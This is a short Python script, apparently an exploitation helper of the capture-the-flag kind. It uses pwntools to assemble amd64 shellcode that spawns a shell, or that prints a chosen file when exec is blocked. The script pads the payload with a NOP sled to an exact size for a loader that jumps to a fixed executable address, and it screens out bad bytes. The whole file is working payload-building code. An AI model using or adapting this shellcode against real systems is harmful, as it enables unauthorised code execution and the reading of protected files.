"""Build shellcode that must be exactly N bytes and avoid bad bytes.

Some loaders copy exactly N bytes to a fixed RWX address and jump there.
Pad with NOPs (or a sled in front) to the exact size, check for forbidden
bytes, and, since the address is fixed, you can embed absolute addresses
(handy for a jump table or a pointer to data placed in the same buffer).
"""
from pwn import asm, context, shellcraft

context.arch = "amd64"


def build(size, bad=b"\x00\n", read_file=None, sled_front=True):
    """read_file: print this file instead of spawning a shell (handy when
    exec is blocked). The path is pushed on the stack, so no NUL bytes."""
    body = asm(shellcraft.cat(read_file) if read_file else shellcraft.sh())
    pad = size - len(body)
    if pad < 0:
        raise ValueError(f"shellcode is {len(body)} bytes, more than {size}")
    code = b"\x90" * pad + body if sled_front else body + b"\x90" * pad
    hits = [hex(b) for b in set(code) if b in bad]
    if hits:
        raise ValueError(f"bad bytes present: {hits}")
    return code


if __name__ == "__main__":
    sc = build(69)
    print(len(sc), sc.hex())
